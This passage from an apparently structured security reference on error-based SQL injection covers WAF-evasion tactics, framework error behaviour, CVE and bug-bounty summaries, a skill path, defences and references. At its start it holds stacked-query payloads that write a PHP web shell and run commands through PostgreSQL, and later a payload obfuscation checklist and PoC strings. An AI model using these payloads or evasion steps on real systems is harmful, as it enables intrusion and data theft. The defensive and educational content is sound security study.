- **MySQL:** `; SELECT "<?php system($_GET['cmd']); ?>" INTO OUTFILE '/var/www/html/shell.php'--` (requires FILE privilege and known web root)
- **PostgreSQL:** `; COPY (SELECT '') TO PROGRAM 'id'--` (requires superuser)

---

## Detection Evasion

### WAF Bypass Strategy for Error-Based Functions

**Priority order when primary error functions are blocked:**

1. Try alternative error functions for the same database (see substitution table in Section 10)
2. Use hex encoding, CHAR() functions, or version-conditional comments to obfuscate function names
3. Use implicit type conversion (no CAST/CONVERT keyword)
4. Use CASE WHEN + arithmetic overflow (no error function keywords at all)
5. Use HTTP-level bypasses (double encoding, HPP, charset confusion, chunked encoding)
6. Use XML entity encoding if the injection point is in a SOAP/XML body

### IDS/WAF Detection Signatures to Avoid

```
EXTRACTVALUE\s*\(        -- EXTRACTVALUE function call
UPDATEXML\s*\(           -- UPDATEXML function call
CONVERT\s*\(\s*int       -- CONVERT to int
CAST\s*\(.*AS\s+int      -- CAST to int
GTID_SUBSET\s*\(         -- GTID function
EXP\s*\(\s*~             -- EXP overflow pattern
FLOOR\s*\(\s*RAND        -- FLOOR+RAND pattern
XPATH syntax error        -- MySQL error output pattern
Conversion failed          -- MSSQL error output pattern
invalid input syntax       -- PostgreSQL error output pattern
```

### Payload Obfuscation Checklist

- [ ] Randomize function name casing (MySQL, MSSQL, Oracle are case-insensitive)
- [ ] Replace spaces with inline comments `/**/`, tabs `%09`, newlines `%0a`
- [ ] Use hex encoding for string arguments (`0x61646d696e` instead of `'admin'`)
- [ ] Wrap error functions inside IF(), COALESCE(), or IIF()
- [ ] Use MySQL version-conditional comments `/*!50000...*/`
- [ ] Avoid CAST/CONVERT keywords (use implicit conversion or :: operator)
- [ ] Split payload across HTTP parameters (HPP)
- [ ] Double URL-encode if backend decodes twice

---

## Variations and Edge Cases

### Direct Error vs. Conditional Error: Dedicated Comparison

| Property | Direct Error Extraction | Conditional Error Oracle |
|----------|------------------------|--------------------------|
| **Data in error message** | YES -- verbatim | NO -- inferred from error/no-error |
| **Characters per request** | 32-8000 (function-dependent) | 1 bit (error vs. no-error) |
| **Speed** | Fast (few requests total) | Slow (7 requests per character with binary search) |
| **Prerequisite** | Verbose error messages visible | Any detectable error state (even generic 500) |
| **WAF evasion difficulty** | Harder (data appears in response body) | Easier (no data in response) |
| **Works with generic error pages** | NO -- need actual error text | YES -- only need 500 vs. 200 |
| **Stealth** | Low (extracted data in logs/responses) | High (only HTTP status differs) |
| **Automation complexity** | Simple regex parsing of error output | Binary search + charset iteration |
| **MySQL functions** | EXTRACTVALUE, UPDATEXML, EXP, BIGINT, GTID_SUBSET | CASE WHEN + IF + overflow |
| **MSSQL functions** | CONVERT, CAST, FOR XML PATH | CASE WHEN + 1/0 |
| **Oracle functions** | XMLType, CTXSYS, UTL_INADDR | CASE WHEN + TO_CHAR(1/0) |
| **PostgreSQL functions** | CAST(x AS int), ::int, query_to_xml | CASE WHEN + 1/(SELECT 0) |
| **SQLite functions** | None (no direct error extraction) | load_extension, abs overflow, json('') |

**When to use which:**

- **Direct error**: Verbose errors visible, speed is important, EXTRACTVALUE/CAST/CONVERT not filtered
- **Conditional error**: Error messages suppressed (generic error page), all direct functions blocked by WAF, maximum stealth needed, SQLite target
- **Hybrid approach**: Use conditional error to confirm injection, then attempt direct error for speed; fall back to conditional if blocked

### Error Functions Deprecated in Newer Versions

| Function | Deprecated/Removed | Notes |
|----------|-------------------|-------|
| PROCEDURE ANALYSE | Deprecated MySQL 5.7.18, removed 8.0 | Useful only for LIMIT clause injection |
| NAME_CONST | Constants only since ~5.6 | Effectively useless in modern MySQL |
| Geometry functions (POLYGON, etc.) | Changed behavior in MySQL 5.6+ | No longer produce useful errors |
| UTL_INADDR | ACL-restricted in Oracle 11g+ | Requires explicit ACL grant |

### Custom Error Handlers That Suppress Errors

Many frameworks implement custom error handling that strips database error details:

- **Django** -- `DEBUG = False` returns generic error page; no database errors visible. But `DEBUG = True` returns the Yellow Debug Page with full SQL query and error.
- **Rails** -- Production mode shows generic 500 page. Development mode shows full backtrace including SQL.
- **Spring Boot** -- `server.error.include-message=never` (default since 2.3+). Older versions may include error detail.
- **Laravel** -- `.env APP_DEBUG=false` suppresses details. `APP_DEBUG=true` shows Ignition page with SQL.
- **Express.js** -- Default error handler shows stack trace only in `development` mode.

**Bypass approaches:**
1. Check if the application has a `?debug=true` or `X-Debug` header that enables verbose errors
2. Look for error details in HTML comments, JavaScript variables, or API JSON responses
3. Check alternative error output locations (server logs via LFI, error monitoring endpoints)
4. Fall back to conditional error oracle (only needs behavioral difference, not error text)

### JSON/API Context Error Formatting

Modern APIs often return errors in structured JSON format:

```json
{"status": "error", "code": 500, "message": "ERROR: invalid input syntax for type integer: \"administrator\""}
```

Error-based extraction works identically -- the attacker reads the `message` field instead of parsing HTML. Some APIs truncate error messages or apply length limits that affect the number of characters extractable per request.

### Framework Error Pages vs. Raw DB Errors

| Source | Typical Content | Extraction Viability |
|--------|----------------|---------------------|
| Raw DB error (PHP `mysqli_error()`) | Full error with data | Direct extraction works |
| Django debug page | Full SQL query + error + traceback | Direct extraction works (data in error) |
| ASP.NET Yellow Screen of Death | Full stack trace with SQL details | Direct extraction works |
| Laravel Ignition | Full SQL + bindings + solution | Direct extraction works |
| Custom 500 page ("An error occurred") | No database detail | Conditional error only |
| Generic JSON `{"error": "Internal Server Error"}` | No database detail | Conditional error only |

---

## Modern Stack Specifics

### Cloud Database Services

- **AWS RDS / Aurora** -- Error messages are standard for the database engine (MySQL, PostgreSQL, etc.). AWS WAF may block common error functions unless bypassed.
- **Azure SQL Database** -- MSSQL errors are standard. Azure Front Door WAF applies additional filtering.
- **Google Cloud SQL** -- Standard database errors. Cloud Armor may intercept known injection patterns.

### ORM and Query Builder Behavior

- **Hibernate/JPA** -- Parameterized by default, but `createNativeQuery()` with string concatenation is vulnerable. Error messages propagate to the caller if not caught.
- **SQLAlchemy** -- `text()` with string formatting is vulnerable. `execute()` with bound parameters is safe.
- **Django ORM** -- Safe by default (`filter()`, `get()` use parameterized queries). `raw()` and `extra()` with string formatting are vulnerable.
- **ActiveRecord (Rails)** -- `where()` with hash/array syntax is safe. `where("column = '#{input}'")` with string interpolation is vulnerable.

### Container/Serverless

- **Docker containers** -- Error verbosity depends on the application config mounted/built into the image. Development images often have verbose errors enabled.
- **AWS Lambda** -- Errors may appear in CloudWatch logs rather than HTTP responses. API Gateway may transform error responses.
- **Kubernetes** -- Ingress controllers may add WAF-like filtering. Pod logs contain raw errors.

---

## Real-World Examples

### CVEs (9 Verified)

> **Note:** CVE-2025-1094 (PostgreSQL libpq string escape bypass) is documented on the [Classic / In-Band SQLi](01-Classic-In-Band.md) page -- it exploits string boundary escape, not error-based extraction.

#### CVE-2024-42005 -- Django JSONField SQL Injection (CVSS 9.8)

**Software:** Django 5.0 before 5.0.8, 4.2 before 4.2.15. **Technique:** SQL injection in `QuerySet.values()` and `values_list()` via crafted JSON object keys. On PostgreSQL, error-based extraction via `CAST((SELECT password FROM auth_user LIMIT 1) AS int)` returns "invalid input syntax for type integer: 'the_actual_password'". **Bounty:** $4,263 (HackerOne Internet Bug Bounty). [NVD](https://nvd.nist.gov/vuln/detail/CVE-2024-42005) | [HackerOne #2646493](https://hackerone.com/reports/2646493)

#### CVE-2023-48788 -- Fortinet FortiClient EMS (CVSS 9.8)

**Software:** FortiClient EMS 7.0.1-7.0.10, 7.2.0-7.2.2. **Technique:** SQL injection in MSSQL backend DAS component. Error-based responses revealed SQL structure. Version 7.0.x exploited via `CONVERT()` on hex-encoded payloads to bypass automatic uppercasing -- a classic MSSQL error-based technique. Stacked queries enabled `xp_cmdshell` RCE. CISA KEV listed; actively exploited from March 2024. [NVD](https://nvd.nist.gov/vuln/detail/CVE-2023-48788)

#### CVE-2023-34362 -- Progress MOVEit Transfer (CVSS 9.8)

**Software:** All MOVEit Transfer versions before 2023.0.2. **Technique:** SQL injection in `/human.aspx`. NVD states attackers could "infer information about the structure and contents of the database." Exploitation chain: SQLi to extract sysadmin API tokens, then deserialization for RCE, then LEMURLOOT webshell deployment. **Scale:** 2,700+ organizations, 93.3 million individuals affected. Largest breach of 2023. Exploited by CL0P ransomware. [NVD](https://nvd.nist.gov/vuln/detail/CVE-2023-34362) | [CISA Advisory](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-158a)

#### CVE-2024-8529 -- LearnPress WordPress Plugin (CVSS 10.0 Wordfence)

**Software:** LearnPress <= 4.2.7. **Technique:** Unauthenticated injection via `c_fields` parameter in `/wp-json/lp/v1/courses/archive-course`. Ghauri confirmed error-based vectors including UPDATEXML and EXTRACTVALUE. [NVD](https://nvd.nist.gov/vuln/detail/CVE-2024-8529)

#### CVE-2024-21514 -- OpenCart Divido Payment Extension (CVSS 8.1)

**Software:** OpenCart Divido payment extension 0.0.0-3.0.3.9. **Technique:** PoC payload: `1 AND EXTRACTVALUE(2524,CONCAT(0x5c,0x716a7a6a71,(SELECT (ELT(2524=2524,1))),0x71716b7071))`. Forces XPATH syntax error that leaks query output. Unauthenticated; module only needs to be installed (even if disabled). [NVD](https://nvd.nist.gov/vuln/detail/CVE-2024-21514)

#### CVE-2023-6360 -- My Calendar WordPress Plugin (CVSS 9.8)

**Software:** My Calendar < 3.4.22. **Technique:** Unauthenticated injection in `from` and `to` parameters within `/my-calendar/v1/events`. Tenable TechBlog confirmed FLOOR() error-based technique alongside boolean and time-based methods. [NVD](https://nvd.nist.gov/vuln/detail/CVE-2023-6360)

#### CVE-2024-2879 -- LayerSlider WordPress Plugin

> **Note:** CVE-2024-2879 (LayerSlider, CVSS 9.8) is documented on the [Union-Based SQLi](03-Union-Based.md) page — UNION extraction was demonstrated as the maximum-impact exploitation technique in the Wordfence $5,500 bounty writeup.

#### CVE-2024-1071 -- Ultimate Member WordPress Plugin (CVSS 9.8)

**Software:** Ultimate Member 2.1.3-2.8.2. **Technique:** Unauthenticated injection in `sorting` parameter when custom usermeta table is enabled. Error-based extraction on MySQL backends with verbose error reporting. 200,000+ active installations. **Bounty:** $2,063 (Wordfence). [NVD](https://nvd.nist.gov/vuln/detail/CVE-2024-1071)

#### CVE-2024-23119 -- Centreon Web (CVSS 8.8)

**Software:** Centreon Web multiple versions. **Technique:** Injection in `insertGraphTemplate` function. User-supplied string passed directly into SQL. Database error messages (including schema info) reflected to attacker. Authenticated, but escalates to RCE. Discovered by ZDI. [NVD](https://nvd.nist.gov/vuln/detail/CVE-2024-23119)

### Bug Bounty Writeups (7)

1. **U.S. Department of Defense** (HackerOne #227102) -- Two error-based SQLi findings. Error messages revealed C# code and internal SQL queries with table/column names. Government VDP (no monetary bounty). [Report](https://hackerone.com/reports/227102)

2. **XPATH Error-Based Injection in Merchant Payment API** (Krunal Savaliya) -- UPDATEXML function used after EXTRACTVALUE was filtered by WAF. MariaDB backend. Extracted version, database name, table names. [Writeup](https://sklnhunt.github.io/posts/xpathinjectionerrorbased/)

3. **Turning Blind Error-Based SQLi to Boolean -- MySQL** (Ozgur Alp) -- EXTRACTVALUE and UPDATEXML blocked by WAF. Pivoted to BIGINT overflow technique. Implemented binary search for character-by-character extraction using error/no-error as boolean oracle. [Writeup](https://ozguralp.medium.com/turning-blind-error-based-sql-injection-into-exploitable-boolean-one-part-2-mysql-ecf1dbe5352f)

4. **Turning Blind Error-Based SQLi to Boolean -- MSSQL** (Ozgur Alp) -- CAST/CONVERT type conversion errors on MSSQL. When direct output was truncated, used error presence/absence as boolean oracle. [Writeup](https://ozguralp.medium.com/turning-blind-error-based-sql-injection-into-an-exploitable-boolean-one-85d6be3ca23b)

5. **Error-Based SQLi with ExtractValue** (FMI Cyber Security / Bagas) -- MySQL EXTRACTVALUE for data extraction. Payload: `extractvalue(rand(),concat(0x3a,<sql_query>))`. Extracted version, user, table names. [Writeup](https://medium.com/fmisec/sql-injection-error-based-with-extractvalue-68ad9d809d64)

6. **Django JSONField SQLi** (HackerOne #2646493) -- CVE-2024-42005. SQL injection via crafted JSON object keys in `values()`/`values_list()`. PostgreSQL error-based via CAST. $4,263 bounty. [Report](https://hackerone.com/reports/2646493)

7. **Error-Based SQLi Challenges -- Bypass Techniques** (Islam Meshrif) -- Demonstrates exploitation when EXTRACTVALUE, UPDATEXML, EXP, NAME_CONST, FLOOR, UUID_TO_BIN are all blacklisted. Catalogs alternative error functions and bypass strategies. [Writeup](https://islammeshriff.medium.com/error-based-sql-injection-challenges-ed2001801117)

### Conference Talks (4)

1. **"Advanced SQL Injection"** -- Joe McCray, DEF CON 17. Comprehensive coverage including MSSQL CONVERT/CAST error extraction, MySQL FLOOR()/RAND() duplicate key errors. Widely cited as "one of the best SQL injection videos." [Slides](https://www.defcon.org/images/defcon-17/dc-17-presentations/defcon-17-joseph_mccray-adv_sql_injection.pdf)

2. **"The Art of Exploiting SQL Injection"** -- Sumit "sid" Siddharth, Black Hat USA 2012. Full-day training covering error-based extraction across MySQL, MSSQL, Oracle, PostgreSQL. Co-author of "SQL Injection: Attacks and Defence" (Syngress). [Info](https://www.blackhat.com/html/bh-us-12/training/courses/bh-us-12-training_exploiting-sql-injection.html)

3. **"Advanced SQL Injection in Oracle Databases"** -- Esteban Martinez Fayo, Black Hat USA 2005. Oracle-specific: PL/SQL function exploitation, error-based information disclosure through DBMS_UTILITY and built-in functions. [Slides](https://blackhat.com/presentations/bh-usa-05/bh-us-05-fayo.pdf)

4. **"SQL Injection in Insert, Update and Delete Statements"** -- Osanda Malith Jayathissa, Ground Zero Summit 2016. Demonstrated UPDATEXML() and EXTRACTVALUE() in INSERT/UPDATE/DELETE contexts. Also covered MULTIPOINT(), POLYGON(), and NAME_CONST() as alternative vectors. [Paper](https://www.exploit-db.com/docs/33253)

### Breaches (2)

1. **MOVEit Transfer / CL0P Ransomware (2023)** -- CVE-2023-34362. SQL injection in `/human.aspx`. Attackers extracted sysadmin API tokens via SQL injection against MySQL/MSSQL/Azure SQL backends. 2,700+ organizations compromised. 93.3 million individuals' data exposed. Victims: British Airways, BBC, Boots, Shell, U.S. Department of Energy, Maximus (11M patient records). Largest breach of 2023. [CISA Advisory](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-158a)

2. **TalkTalk Data Breach (2015)** -- SQL injection in three legacy web pages inherited from Tiscali acquisition. Unpatched database (fix available for 3.5 years). Verbose error messages aided reconnaissance and helped attackers refine injection queries. 156,959 customer records stolen. TalkTalk fined GBP 400,000 by ICO. [Wikipedia](https://en.wikipedia.org/wiki/2015_TalkTalk_data_breach)

---

## Skill Progression Path

### Beginner (Weeks 1-2)

1. Read PortSwigger Web Security Academy SQL injection learning path (free)
2. Complete "Visible error-based SQL injection" lab (PRACTITIONER)
3. Complete "Blind SQL injection with conditional errors" lab (PRACTITIONER)
4. Practice on DVWA (Low security) -- trigger MySQL errors manually
5. Learn to read MySQL, MSSQL, PostgreSQL error messages and identify extracted data

### Intermediate (Weeks 3-4)

1. Learn all MySQL error functions (EXTRACTVALUE, UPDATEXML, FLOOR+RAND, EXP, BIGINT)
2. Learn MSSQL CAST/CONVERT and FOR XML PATH bulk extraction
3. Practice Oracle XMLType and CTXSYS.DRITHSX.SN
4. Master the 32-character limit bypass with SUBSTRING chunking
5. Use sqlmap `--technique=E` with increasing `--level` and `--risk` values
6. Complete SQLi-labs Lessons 5-6 (error-based specific)

### Advanced (Weeks 5-8)

1. Master conditional error oracle extraction (CASE WHEN + binary search)
2. Learn WAF bypass techniques (function substitution, encoding, HPP)
3. Study lesser-known functions: GTID_SUBSET, JSON_KEYS, UUID_TO_BIN, BIN_TO_UUID
4. Practice geospatial function errors (ST_LatFromGeoHash, ST_GeomFromGeoJSON)
5. Study DIOS (Dump In One Shot) techniques for bulk extraction
6. Read real-world writeups and replicate techniques in lab environments

### Expert (Ongoing)

1. Develop custom sqlmap tamper scripts for WAF-protected targets
2. Study novel techniques (JSON_TABLE, WAFFLED parsing discrepancy, charset confusion)
3. Understand Oracle Base64-optimized XMLType for maximum extraction per request
4. Master error-based extraction in INSERT/UPDATE/DELETE contexts
5. Chain error-based SQLi to RCE via stacked queries
6. Contribute to public research: discover new error functions in new database versions

---

## Defensive Countermeasures

### Primary Defense: Parameterized Queries

Parameterized queries (prepared statements) eliminate SQL injection entirely by separating code from data at the protocol level. The database receives the query structure and the data values through separate channels, making it impossible for user input to alter the query's syntax.

```java
// VULNERABLE: String concatenation
String query = "SELECT * FROM users WHERE id = '" + input + "'";

// SECURE: Parameterized query
PreparedStatement stmt = conn.prepareStatement("SELECT * FROM users WHERE id = ?");
stmt.setString(1, input);
```

```python
# VULNERABLE: f-string interpolation
cursor.execute(f"SELECT * FROM users WHERE id = '{user_input}'")

# SECURE: Parameterized query
cursor.execute("SELECT * FROM users WHERE id = %s", (user_input,))
```

```php
// VULNERABLE: Direct concatenation
$query = "SELECT * FROM users WHERE id = '$id'";

// SECURE: Prepared statement (PDO)
$stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?");
$stmt->execute([$id]);
```

### Error Message Suppression (Defense Against CWE-209)

Even if SQL injection exists, error-based extraction fails without verbose errors. This is defense in depth -- it removes the error-based data channel but does not fix the underlying vulnerability.

**PHP:**
```ini
display_errors = Off
log_errors = On
error_reporting = E_ALL & ~E_NOTICE
```

**Django:**
```python
# settings.py
DEBUG = False
```

**ASP.NET (web.config):**
```xml
<customErrors mode="On" defaultRedirect="~/Error.aspx" />
```

**Java/Spring:**
```java
// Custom error handler -- log internally, return generic message
@ExceptionHandler(SQLException.class)
public ResponseEntity<String> handleSqlException(SQLException e) {
    logger.error("Database error", e);
    return ResponseEntity.status(500).body("An internal error occurred");
}
```

**Express.js:**
```javascript
// Production error handler -- no stack traces
app.use((err, req, res, next) => {
    console.error(err.stack);
    res.status(500).json({ error: 'Internal server error' });
});
```

### Why Error Suppression Alone Is NOT Sufficient

From CAPEC-7: "Although suppressing database error messages are considered best practice, the suppression alone is not sufficient to prevent SQL Injection." When errors are suppressed, attackers fall back to:

- Boolean-based blind extraction (page content differences)
- Time-based blind extraction (response delay)
- Out-of-band extraction (DNS/HTTP exfiltration)

Error suppression removes ONE data channel. Parameterized queries are the only complete fix.

### Defense in Depth Checklist

1. **Parameterized queries** -- eliminates injection entirely (primary defense)
2. **Input validation** -- whitelist acceptable characters, reject known-bad patterns
3. **Error message suppression** -- custom error pages, no database details in responses
4. **Least privilege** -- database user should have minimal permissions (no FILE, no xp_cmdshell)
5. **WAF rules** -- detect common error functions (EXTRACTVALUE, UPDATEXML, CONVERT, CAST)
6. **Custom error pages** -- generic 500 page with no information leakage
7. **Log monitoring** -- alert on patterns: repeated 500 errors, SQL keywords in parameters, error function names in request logs

---

## References

### Standards and Taxonomies

- [CWE-89: Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html)
- [CWE-209: Generation of Error Message Containing Sensitive Information](https://cwe.mitre.org/data/definitions/209.html)
- [CAPEC-7: Blind SQL Injection](https://capec.mitre.org/data/definitions/7.html)
- [OWASP WSTG: Testing for SQL Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection)

### Labs and Practice

- [PortSwigger: Visible Error-Based SQL Injection Lab](https://portswigger.net/web-security/sql-injection/blind/lab-sql-injection-visible-error-based)
- [PortSwigger: Blind SQL Injection with Conditional Errors Lab](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors)
- [PortSwigger: SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

### Payload References

- [PayloadsAllTheThings -- MySQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/MySQL%20Injection.md)
- [PayloadsAllTheThings -- PostgreSQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/PostgreSQL%20Injection.md)
- [PayloadsAllTheThings -- Oracle SQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/OracleSQL%20Injection.md)
- [NetSPI SQL Injection Wiki -- Error Based Injection](https://sqlwiki.netspi.com/injectionTypes/errorBased/)
- [Advanced SQL Injection Cheatsheet -- MSSQL Error Based](https://github.com/kleiton0x00/Advanced-SQL-Injection-Cheatsheet/blob/main/MSSQL%20-%20Error%20Based%20SQLi/README.md)

### Security Research

- [BIGINT Overflow Error Based SQL Injection -- Osanda Malith (2015)](https://osandamalith.com/2015/07/08/bigint-overflow-error-based-sql-injection/)
- [MySQL Error Based SQL Injection Using EXP -- Exploit-DB](https://www.exploit-db.com/docs/english/37953-mysql-error-based-sql-injection-using-exp.pdf)
- [Optimized Oracle Error-Based SQLi via XMLType + Base64 -- xassiz](https://gist.github.com/xassiz/7aa20b670d7e44da665c3e28f216a927)
- [Advanced MSSQL Injection Tricks -- PT SWARM](https://swarm.ptsecurity.com/advanced-mssql-injection-tricks/)
- [MySQL Injection in UPDATE, INSERT and DELETE -- Osanda Malith](https://osandamalith.com/2017/02/08/mysql-injection-in-update-insert-and-delete/)
- [Error Based SQL Injection Tricks -- Rafay Baloch](https://www.rafaybaloch.com/2017/06/error-based-sql-injection-tricks-in.html)
- [JS-ON Security-OFF: JSON-Based SQL WAF Bypass -- Claroty Team82 (2022)](https://claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf)
- [WAFFLED: Exploiting Parsing Discrepancies -- ACSAC 2025](https://arxiv.org/abs/2503.10846)

### Tools

- [sqlmap -- Automatic SQL Injection Tool](https://github.com/sqlmapproject/sqlmap)
- [sqlmap Error-Based Payloads XML](https://github.com/sqlmapproject/sqlmap/blob/master/data/xml/payloads/error_based.xml)
- [sqlmap SQL Injection Techniques -- DeepWiki](https://deepwiki.com/sqlmapproject/sqlmap/3-sql-injection-techniques)
- [Ghauri -- Advanced SQL Injection Tool](https://github.com/r0oth3x49/ghauri)

### Academic Papers

- Lin, H. et al. (2024) "SQL Injection Attack Detection Based on Error Code Knowledge." Proceedings IoTCIT 2023. [Springer](https://doi.org/10.1007/978-981-97-2757-5_50) -- 97.34% detection accuracy using error code knowledge base
- "SQL injection attack: Detection, prioritization & prevention" (2024). [ScienceDirect](https://www.sciencedirect.com/science/article/pii/S221421262400173X)

### Conference Talks

- [DEF CON 17 -- Joe McCray: Advanced SQL Injection](https://www.defcon.org/images/defcon-17/dc-17-presentations/defcon-17-joseph_mccray-adv_sql_injection.pdf)
- [Black Hat USA 2005 -- Esteban Martinez Fayo: Advanced SQL Injection in Oracle](https://blackhat.com/presentations/bh-usa-05/bh-us-05-fayo.pdf)
- [Black Hat USA 2012 -- Sumit Siddharth: The Art of Exploiting SQL Injection](https://www.blackhat.com/html/bh-us-12/training/courses/bh-us-12-training_exploiting-sql-injection.html)
- [Ground Zero Summit 2016 -- Osanda Malith: SQL Injection in INSERT/UPDATE/DELETE](https://www.exploit-db.com/docs/33253)

### Bug Bounty Writeups

- [HackerOne #227102 -- U.S. DoD Error-Based SQLi](https://hackerone.com/reports/227102)
- [HackerOne #2646493 -- Django CVE-2024-42005](https://hackerone.com/reports/2646493)
- [XPATH Error-Based Injection -- Krunal Savaliya](https://sklnhunt.github.io/posts/xpathinjectionerrorbased/)
- [Turning Blind Error-Based SQLi to Boolean (MySQL) -- Ozgur Alp](https://ozguralp.medium.com/turning-blind-error-based-sql-injection-into-exploitable-boolean-one-part-2-mysql-ecf1dbe5352f)
- [Turning Blind Error-Based SQLi to Boolean (MSSQL) -- Ozgur Alp](https://ozguralp.medium.com/turning-blind-error-based-sql-injection-into-an-exploitable-boolean-one-85d6be3ca23b)
- [Error-Based SQLi with ExtractValue -- FMI/Bagas](https://medium.com/fmisec/sql-injection-error-based-with-extractvalue-68ad9d809d64)
- [Error-Based SQLi Challenges -- Islam Meshrif](https://islammeshriff.medium.com/error-based-sql-injection-challenges-ed2001801117)

### CVEs

- [CVE-2024-42005 -- Django JSONField (CVSS 9.8)](https://nvd.nist.gov/vuln/detail/CVE-2024-42005)
- [CVE-2023-48788 -- FortiClient EMS (CVSS 9.8)](https://nvd.nist.gov/vuln/detail/CVE-2023-48788)
- [CVE-2023-34362 -- MOVEit Transfer (CVSS 9.8)](https://nvd.nist.gov/vuln/detail/CVE-2023-34362)
- [CVE-2024-8529 -- LearnPress (CVSS 10.0 Wordfence)](https://nvd.nist.gov/vuln/detail/CVE-2024-8529)
- [CVE-2024-21514 -- OpenCart Divido (CVSS 8.1)](https://nvd.nist.gov/vuln/detail/CVE-2024-21514)
- [CVE-2023-6360 -- My Calendar (CVSS 9.8)](https://nvd.nist.gov/vuln/detail/CVE-2023-6360)
- [CVE-2024-1071 -- Ultimate Member (CVSS 9.8)](https://nvd.nist.gov/vuln/detail/CVE-2024-1071)
- [CVE-2024-23119 -- Centreon Web (CVSS 8.8)](https://nvd.nist.gov/vuln/detail/CVE-2024-23119)

---

## AI Agent Metadata

```yaml
id: WEB-CAT01-SQLi-ErrorBased
type: vulnerability
category: CAT-01 Injection Attacks
subcategory: SQL Injection
variant: Error-Based
severity: CRITICAL
cvss_base: 9.8
cwe:
  - CWE-89   # SQL Injection (root cause)
  - CWE-209  # Error Message Information Disclosure (enabling condition)
capec:
  - CAPEC-7   # Blind SQL Injection (error oracle variant)
owasp:
  - A05:2025  # Security Misconfiguration (verbose errors)
  - A03:2021  # Injection
attack_vector: Network
authentication_required: false (typical)
user_interaction: None
sub_techniques:
  - direct_error_extraction    # Data visible IN the error message
  - conditional_error_oracle   # Error/no-error as boolean signal
databases_covered:
  - MySQL (15 error functions)
  - MSSQL (8 error functions)
  - PostgreSQL (6 error functions)
  - Oracle (9 error functions)
  - SQLite (5 conditional error functions)
total_error_functions: 43
total_payloads: 100+
waf_bypass_techniques: 20
cves_documented: 9
writeups_documented: 7
talks_documented: 4
breaches_documented: 2
primary_tools:
  - sqlmap (--technique=E)
  - Burp Suite (Repeater + Intruder)
  - Ghauri
detection_regex:
  mysql: "/XPATH syntax error: '(.+?)'/; /Duplicate entry '(.+?)' for key/; /BIGINT value is out of range/; /Malformed GTID set specification '(.+?)'/; /DOUBLE value is out of range/"
  mssql: "/Conversion failed when converting the (?:n?varchar|ntext) value '(.+?)' to data type int/"
  postgresql: "/ERROR: invalid input syntax for (?:type )?(?:integer|numeric): \"(.+?)\"/; /ERROR: division by zero/"
  oracle: "/LPX-\\d+: namespace prefix \"(.+?)\" is not declared/; /ORA-292257: host (.+?) unknown/; /DRG-11701: thesaurus (.+?) does not exist/"
  sqlite: "/integer overflow/; /not authorized/; /malformed JSON/"
related_pages:
  - 01-Classic-In-Band.md
  - 03-Union-Based.md
  - 04-Boolean-Based-Blind.md
  - 05-Time-Based-Blind.md
```
